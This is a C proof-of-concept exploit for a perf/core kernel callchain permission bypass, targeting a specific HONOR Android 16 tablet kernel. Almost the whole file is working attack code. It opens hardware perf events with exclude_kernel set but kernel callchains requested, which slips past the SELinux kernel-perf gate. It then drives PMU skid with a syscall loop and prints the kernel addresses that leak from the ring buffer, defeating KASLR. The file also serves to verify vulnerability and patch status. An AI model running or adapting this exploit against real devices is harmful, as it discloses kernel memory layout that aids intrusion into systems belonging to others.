/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 */

/*
 * CVE-2026-98937 - perf/core: kernel callchain permission check bypass
 * (information disclosure; no privilege escalation)
 *
 * Target : HONOR YLP-W00 (MagicPad3 Pro 13.3), Android 16 / MagicOS 10.0.0
 * Kernel : 6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k
 * SELinux: Enforcing (shell domain; perf_event { kernel } denied)
 * Patches: absent; fixed by "perf/core: Check kernel access when kernel
 *          callchains are requested" (stable 6.12.113 and later)
 * Mitig. : KASLR=on (CONFIG_RANDOMIZE_BASE=y, VA_BITS=39)
 *          FRAME_POINTER=y; perf_event_paranoid=-1 (SELinux is the gate)
 * Status : POC (kernel callchain leak; no uid-0 stage)
 *
 * Root cause
 * ----------
 * perf_event_open() only called perf_allow_kernel() when !attr.exclude_kernel.
 * With attr.exclude_kernel=1 a task may still request kernel callchains
 * (sample_type & PERF_SAMPLE_CALLCHAIN, exclude_callchain_kernel=0), so the
 * paranoid/SELinux kernel-perf gate is skipped.  Hardware events configured
 * to count only user mode can still overflow late (skid) and be delivered in
 * kernel context, where the kernel part of the callchain is captured.
 *
 * Verification
 * ------------
 *   [A] exclude_kernel=0           -> expected EACCES (kernel perf gate)
 *   [B] exclude_kernel=1, eck=1    -> event allowed, no kernel callchain frames
 *   [C] exclude_kernel=1, eck=0    -> event allowed on a vulnerable kernel and
 *                                     kernel callchain frames are observed
 *
 * Exit codes: 0 vulnerable (gate bypassed + kernel frames leaked)
 *             2 pre-check refused      3 inconclusive (opened, no frames)
 *             4 denied at open (fixed/enforced)
 *             5 no kernel-perf restriction to bypass
 *             6 setup error            1 usage error
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <time.h>
#include <stdint.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <linux/perf_event.h>

#include "vuln_precheck.h"

#define RING_PAGES	64
#define DEFAULT_PERIOD	1000ULL
#define DEFAULT_SECONDS	2

/* Perf sample layout used here: PERF_SAMPLE_IP, PERF_SAMPLE_CALLCHAIN. */
#define SAMPLE_IP_OFF	0
#define SAMPLE_NR_OFF	8
#define SAMPLE_IPS_OFF	16

enum {
	RC_VULN = 0,
	RC_USAGE = 1,
	RC_PRECHECK = 2,
	RC_INCONCLUSIVE = 3,
	RC_DENIED = 4,
	RC_UNRESTRICTED = 5,
	RC_SETUP = 6,
};

struct sample_stats {
	unsigned long samples;
	unsigned long kernel_ctx;
	unsigned long kernel_ip;
	unsigned long kernel_cc_samples;
	unsigned long kernel_cc_entries;
	uint64_t first_kernel_ip;
	uint64_t first_cc[8];
	int n_first_cc;
};

static long page_size;
static size_t ring_data_size;

static int read_int_file(const char *path)
{
	FILE *f = fopen(path, "r");
	int v = -1;

	if (!f)
		return -1;
	if (fscanf(f, "%d", &v) != 1)
		v = -1;
	fclose(f);
	return v;
}

/*
 * Kernel-space pointers on arm64 live in the top half.  PERF_CONTEXT_*
 * markers are negative values in the last 4 KiB of the address space
 * (PERF_CONTEXT_HV=-32 ... PERF_CONTEXT_GUEST_USER=-2560), so anything
 * below 0xfffffffffffff000 is a real pointer.
 */
static int is_kernel_ptr(uint64_t addr)
{
	return addr >= 0xffff000000000000ULL && addr < 0xfffffffffffff000ULL;
}

static void ring_read(struct perf_event_mmap_page *meta, uint64_t off,
		      void *dst, size_t len)
{
	uint8_t *data = (uint8_t *)meta + page_size;
	uint8_t *out = dst;
	size_t i;

	for (i = 0; i < len; i++)
		out[i] = data[(off + i) & (ring_data_size - 1)];
}

static void parse_sample(struct perf_event_mmap_page *meta, uint64_t payload,
			 uint32_t len, uint32_t misc, struct sample_stats *st)
{
	uint64_t ip = 0, nr = 0, i;
	uint32_t avail;
	int found = 0;

	if (len < SAMPLE_IPS_OFF)
		return;
	ring_read(meta, payload + SAMPLE_IP_OFF, &ip, sizeof(ip));
	if (is_kernel_ptr(ip)) {
		st->kernel_ip++;
		if (!st->first_kernel_ip)
			st->first_kernel_ip = ip;
	}

	ring_read(meta, payload + SAMPLE_NR_OFF, &nr, sizeof(nr));
	avail = len - SAMPLE_IPS_OFF;
	if (nr > avail / sizeof(uint64_t))
		nr = avail / sizeof(uint64_t);

	for (i = 0; i < nr; i++) {
		uint64_t addr;

		ring_read(meta, payload + SAMPLE_IPS_OFF + i * sizeof(addr),
			  &addr, sizeof(addr));
		if (!is_kernel_ptr(addr))
			continue;
		st->kernel_cc_entries++;
		found = 1;
		if (st->n_first_cc < (int)(sizeof(st->first_cc) /
					   sizeof(st->first_cc[0])))
			st->first_cc[st->n_first_cc++] = addr;
	}
	if (found)
		st->kernel_cc_samples++;
	if (misc & PERF_RECORD_MISC_KERNEL)
		st->kernel_ctx++;
}

static void consume_ring(struct perf_event_mmap_page *meta,
			 struct sample_stats *st)
{
	uint64_t head = meta->data_head;
	uint64_t tail = meta->data_tail;

	__sync_synchronize();
	while (tail < head) {
		struct perf_event_header hdr;

		ring_read(meta, tail & (ring_data_size - 1), &hdr, sizeof(hdr));
		if (hdr.size < sizeof(hdr) || hdr.size > 0xfff0)
			break;
		if (hdr.type == PERF_RECORD_SAMPLE) {
			st->samples++;
			parse_sample(meta, tail + sizeof(hdr),
				     hdr.size - sizeof(hdr), hdr.misc, st);
		}
		tail += hdr.size;
		meta->data_tail = tail;
	}
}

static int open_event(uint64_t config, int exclude_kernel,
		      int exclude_callchain_kernel, uint64_t sample_type,
		      uint64_t period)
{
	struct perf_event_attr attr;
	int fd;

	memset(&attr, 0, sizeof(attr));
	attr.type = PERF_TYPE_HARDWARE;
	attr.size = sizeof(attr);
	attr.config = config;
	attr.sample_period = period;
	attr.sample_type = sample_type;
	attr.exclude_kernel = exclude_kernel ? 1 : 0;
	attr.exclude_callchain_kernel = exclude_callchain_kernel ? 1 : 0;
	attr.disabled = 1;
	attr.wakeup_events = 1;
	attr.exclude_hv = 1;

	fd = syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
	return fd;
}

/*
 * The syscall-heavy loop makes the PMU overflow land at the user/kernel
 * boundary (svc entry), which is the skid path described in
 * sample_is_allowed(): a user-only counter may still take its overflow
 * interrupt with kernel pt_regs.
 */
static void run_workload(struct perf_event_mmap_page *meta,
			 struct sample_stats *st, int seconds)
{
	time_t end = time(NULL) + seconds;
	unsigned long n = 0;

	while (time(NULL) < end) {
		syscall(__NR_getpid);
		n++;
		if ((n & 0x3ff) == 0)
			consume_ring(meta, st);
	}
}

static int sample_case(uint64_t config, int exclude_callchain_kernel,
		       uint64_t period, int seconds, struct sample_stats *st,
		       int *open_err)
{
	struct perf_event_mmap_page *meta;
	int fd;

	memset(st, 0, sizeof(*st));
	fd = open_event(config, 1, exclude_callchain_kernel,
			PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN, period);
	if (fd < 0) {
		*open_err = errno;
		return -1;
	}

	meta = mmap(NULL, (1 + RING_PAGES) * page_size, PROT_READ | PROT_WRITE,
		    MAP_SHARED, fd, 0);
	if (meta == MAP_FAILED) {
		*open_err = errno;
		close(fd);
		return -1;
	}

	ioctl(fd, PERF_EVENT_IOC_RESET, 0);
	ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
	run_workload(meta, st, seconds);
	ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
	consume_ring(meta, st);

	munmap(meta, (1 + RING_PAGES) * page_size);
	close(fd);
	return 0;
}

static int find_hw_config(uint64_t *config_out)
{
	static const uint64_t configs[] = {
		PERF_COUNT_HW_CPU_CYCLES,
		PERF_COUNT_HW_INSTRUCTIONS,
	};
	size_t i;

	for (i = 0; i < sizeof(configs) / sizeof(configs[0]); i++) {
		int fd = open_event(configs[i], 1, 1, PERF_SAMPLE_IP,
				    DEFAULT_PERIOD);

		if (fd >= 0) {
			close(fd);
			*config_out = configs[i];
			return 0;
		}
	}
	return -1;
}

static void report_stats(const char *tag, const struct sample_stats *st)
{
	int i;

	printf("[%s] samples=%lu kernel_ctx=%lu kernel_ip=%lu "
	       "cc_samples=%lu cc_entries=%lu\n",
	       tag, st->samples, st->kernel_ctx, st->kernel_ip,
	       st->kernel_cc_samples, st->kernel_cc_entries);
	if (st->first_kernel_ip)
		printf("[%s] first kernel ip: 0x%016llx\n", tag,
		       (unsigned long long)st->first_kernel_ip);
	if (st->n_first_cc) {
		printf("[%s] first kernel callchain addresses:", tag);
		for (i = 0; i < st->n_first_cc; i++)
			printf(" 0x%016llx",
			       (unsigned long long)st->first_cc[i]);
		printf("\n");
	}
}

static void report_environment(void)
{
	int enforce = read_int_file("/sys/fs/selinux/enforce");
	int paranoid = read_int_file("/proc/sys/kernel/perf_event_paranoid");

	printf("[env] uid=%d euid=%d selinux=%s perf_event_paranoid=%d\n",
	       (int)getuid(), (int)geteuid(),
	       enforce == 1 ? "Enforcing" :
	       enforce == 0 ? "Permissive" : "unknown", paranoid);
}

static void usage(const char *prog)
{
	printf("usage: %s [--check] [--force] [--duration N] [--period N]\n",
	       prog);
	printf("  --check       pre-check only, do not open perf events\n");
	printf("  --force       run on an unlisted kernel release\n");
	printf("  --duration N  sampling seconds per case (default %d)\n",
	       DEFAULT_SECONDS);
	printf("  --period N    sample period in cycles (default %llu)\n",
	       (unsigned long long)DEFAULT_PERIOD);
}

int main(int argc, char **argv)
{
	struct sample_stats st_b, st_c;
	uint64_t config, period = DEFAULT_PERIOD;
	int seconds = DEFAULT_SECONDS;
	int pc, i, err_a = 0, err_b = 0, err_c = 0;
	int fd_a, denied_a, opened_c;

	for (i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--duration") && i + 1 < argc) {
			seconds = atoi(argv[++i]);
		} else if (!strcmp(argv[i], "--period") && i + 1 < argc) {
			period = strtoull(argv[++i], NULL, 0);
		} else if (!strcmp(argv[i], "--check") ||
			   !strcmp(argv[i], "--force")) {
			/* handled by vuln_precheck() */
		} else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
			usage(argv[0]);
			return RC_USAGE;
		} else {
			printf("[-] unknown argument: %s\n", argv[i]);
			usage(argv[0]);
			return RC_USAGE;
		}
	}
	if (seconds < 1 || seconds > 60 || period < 1) {
		printf("[-] invalid duration/period\n");
		return RC_USAGE;
	}

	page_size = sysconf(_SC_PAGESIZE);
	ring_data_size = (size_t)RING_PAGES * page_size;

	pc = vuln_precheck("poc", argc, argv, 0, 0);
	if (pc == VULN_PRECHECK_EXIT_OK) {
		report_environment();
		return RC_VULN;
	}
	if (pc != 0)
		return RC_PRECHECK;

	report_environment();

	if (find_hw_config(&config) < 0) {
		printf("[-] no usable hardware PMU event (cycles/instructions)\n");
		printf("[-] software events are filtered in kernel context and "
		       "cannot exercise this path\n");
		return RC_SETUP;
	}
	printf("[cfg] using PERF_COUNT_HW_%s, period=%llu, duration=%ds\n",
	       config == PERF_COUNT_HW_CPU_CYCLES ? "CPU_CYCLES" :
	       config == PERF_COUNT_HW_INSTRUCTIONS ? "INSTRUCTIONS" : "?",
	       (unsigned long long)period, seconds);

	/* [A] kernel sampling: the access this CVE bypasses. */
	fd_a = open_event(config, 0, 0, PERF_SAMPLE_IP, period);
	denied_a = fd_a < 0 && (errno == EACCES || errno == EPERM);
	if (fd_a >= 0) {
		err_a = 0;
		close(fd_a);
		printf("[A] exclude_kernel=0: open allowed -> no kernel-perf "
		       "restriction to bypass\n");
	} else {
		err_a = errno;
		printf("[A] exclude_kernel=0: errno=%d (%s) -> %s\n", err_a,
		       strerror(err_a),
		       denied_a ? "restriction active" : "unexpected failure");
		if (!denied_a)
			return RC_SETUP;
	}

	/* [B] user-only event without kernel callchains: control. */
	if (sample_case(config, 1, period, seconds, &st_b, &err_b) < 0) {
		printf("[B] exclude_callchain_kernel=1: open failed errno=%d "
		       "(%s)\n", err_b, strerror(err_b));
		return RC_SETUP;
	}
	report_stats("B", &st_b);

	/* [C] the vulnerable combination. */
	if (sample_case(config, 0, period, seconds, &st_c, &err_c) < 0) {
		printf("[C] exclude_callchain_kernel=0: open failed errno=%d "
		       "(%s)\n", err_c, strerror(err_c));
		if ((err_c == EACCES || err_c == EPERM) && denied_a) {
			printf("[verdict] DENIED: the kernel-callchain request is "
			       "subject to the kernel-perf gate (fixed/enforced)\n");
			return RC_DENIED;
		}
		return RC_SETUP;
	}
	report_stats("C", &st_c);
	opened_c = 1;

	if (!denied_a) {
		printf("[verdict] UNRESTRICTED: kernel perf is already allowed "
		       "to this process; case C is not a permission bypass\n");
		return RC_UNRESTRICTED;
	}
	if (st_b.kernel_cc_entries) {
		printf("[verdict] INCONCLUSIVE: control B collected kernel "
		       "frames too; callchain filtering is not behaving as "
		       "expected\n");
		return RC_INCONCLUSIVE;
	}
	if (!st_c.kernel_cc_entries) {
		printf("[verdict] INCONCLUSIVE: case C opened the gate-bypassing "
		       "event but no kernel frames were sampled; retry with a "
		       "longer --duration or different --period\n");
		return RC_INCONCLUSIVE;
	}

	printf("[verdict] VULNERABLE: exclude_kernel=1 skipped the kernel-perf "
	       "gate, yet %lu kernel callchain frames were disclosed in %lu "
	       "samples\n", st_c.kernel_cc_entries, st_c.kernel_cc_samples);
	printf("[verdict] control A was denied, so case C bypassed the "
	       "kernel-perf restriction; opened=%d\n", opened_c);
	return RC_VULN;
}
